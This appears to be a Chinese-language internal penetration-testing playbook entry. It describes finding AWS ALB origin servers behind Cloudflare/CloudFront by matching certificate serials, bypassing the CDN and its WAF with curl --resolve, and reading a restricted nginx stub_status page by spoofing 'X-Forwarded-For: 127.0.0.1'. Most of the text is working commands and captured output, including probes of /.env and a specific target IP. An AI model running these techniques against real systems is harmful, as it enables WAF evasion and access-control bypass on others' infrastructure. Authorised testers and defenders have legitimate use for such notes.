# AWS ALB 双 origin 反查 + 直连绕过 CDN：证书 serial 确权 → 跳过 Cloudflare/CloudFront → 读源站实时 stub_status

来源：task#242 / finding_id=3888（verified / confirmed / medium）

## 0. 适用面与思路

- 目标形态：CDN 前置（Cloudflare / CloudFront）→ AWS ALB → nginx 源站
- 同一条 ALB 往往有多台同证书后端（多 AZ / 多节点），**不止 DNS 当前解析到的那一台**
- 确权判据用 **证书 serial 逐位一致**，不要只看 CN/SAN：
  同一 CN 可能同时出现在第三方多租户 ALB 上（实测 awselb 候选池里 7 台是别人的）
- 找到 origin 后，`--resolve` 直连即绕过 CDN 层的 WAF / 分发策略

候选池来源：FOFA/空间测绘 `cert="<apex>"` + `server="awselb/2.0"`、CT 日志 serial/SAN、同 ASN 弹性 IP 段反查。

## 1. 候选确权（TLS 三态，不发 HTTP）

```bash
H='ephemeral.<apex>'
KNOWN='<已知 origin IP>'
for IP in <candidate-ips>; do
  echo "== $IP"
  timeout 8 openssl s_client -connect $IP:443 -servername $H </dev/null 2>/dev/null \
    | openssl x509 -noout -subject -issuer -serial 2>/dev/null
done
```

命中形态（第二台 origin）：

```text
subject=CN=ephemeral.<apex>
issuer=C=US, O=Amazon, CN=Amazon RSA 2048 M04
serial=055B9CA3780566CAB79BDA54573B8141      # 与已知 origin 完全相同
```

- 同 serial 的两台 IP 均公网可达，且都在出活流量（stub_status 计数持续增长）
- 9 台 NO_CERT、7 台为无关第三方多租户 ALB（verygoodsecurity / bancoestado / arc.pub / dequelabs / vidmob / splunkcloud / Lightsail）→ 全部排除

## 2. 直连验证：确认完全跳过 CDN

```bash
IP='18.214.163.171'
curl -sS -k --noproxy '*' --resolve $H:443:$IP \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/130' \
  -D - -o body.html "https://$H/"
```

```text
HTTP 404 | content-length: 548
（nginx 默认页；响应头无 server: CloudFront、无 via、无 x-amz-cf-pop）
```

对照：同一 URL 走公网 CDN 时响应头含 `server: CloudFront`、`x-cache: Error from cloudfront`、`x-amz-cf-pop: FRA60-P4`。
头族差异即「直连未经过任何 CDN 层」的判据。

## 3. 主判据：直连 + 单变量差分读实时 stub_status

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) ... Chrome/130'

# 基线：403 + nginx 原生 403 页（<hr><center>nginx</center>）
curl -sS -k --noproxy '*' --resolve $H:443:$IP -A "$UA" "https://$H/nginx_status" \
  -o neg.html -w 'NEG %{http_code} %{size_download}\n'

# 单变量：只加一个头
curl -sS -k --noproxy '*' --resolve $H:443:$IP -A "$UA" \
  -H 'X-Forwarded-For: 127.0.0.1' "https://$H/nginx_status"
```

```text
HTTP 200 | 115B | text/plain
Active connections: 2
server accepts handled requests
 2043118 2043118 2165796
Reading: 0 Writing: 1 Waiting: 1
```

实时性：连发 3 次，`accepts` 单调递增（本例 2044760 → 2042752 起持续增长，两台 origin 各自计）。
XFF 的完整绕过指纹（取最左段、只认 loopback、X-Real-IP 无效等）见 kb#28835。

## 4. 前置组件确认

```bash
curl -sS -A "$UA" -H "Host: $H" http://$IP/ -D -
```

```text
HTTP 301 | 134B | Server: awselb/2.0 | Location: https://$H:443/
```

## 5. 排除夸大（Host / 路径矩阵）

- 固定 IP、逐 Host 请求（主域、ws/auth/wallet/pay/media、随机名、localhost）：
  仅目标 host → `404 | 548B`；其余全部 `404 | 0B` 且 sha = `e3b0c44298fc1c14`（ALB 默认无匹配规则）
- 对目标 host 扫 `/health /metrics /.env /robots.txt /socket.io/ /debug /status /api /ws /vite /_next/ /config.js`：
  全 `404 | 548B` ⇒ 未发现同机其它 server 块或管理面

结论：风险限于「CDN 层旁路 + 运维指标泄露」，未取得业务数据 ⇒ medium。

## 6. 常见假阴性 / 坑

| 现象 | 原因 |
|---|---|
| 候选 IP TLS 握手失败 / NO_CERT | 该 IP 不是 443 服务，或需要正确 SNI |
| 证书 CN/SAN 匹配但 serial 不同 | 第三方多租户 ALB，不是自家 origin |
| 直连后仍看到 CloudFront 头 | 没加 `--resolve`，或没加 `--noproxy '*'` |
| /nginx_status 403 且页脚不是 nginx | 被 CDN/WAF 拦在前面，没到源站 |
| 404 而非 403/200 | 该 location 不存在（换 `/status`、`/basic_status`） |
| 200 但非五段文本 | 应用层兜底接管（假命中） |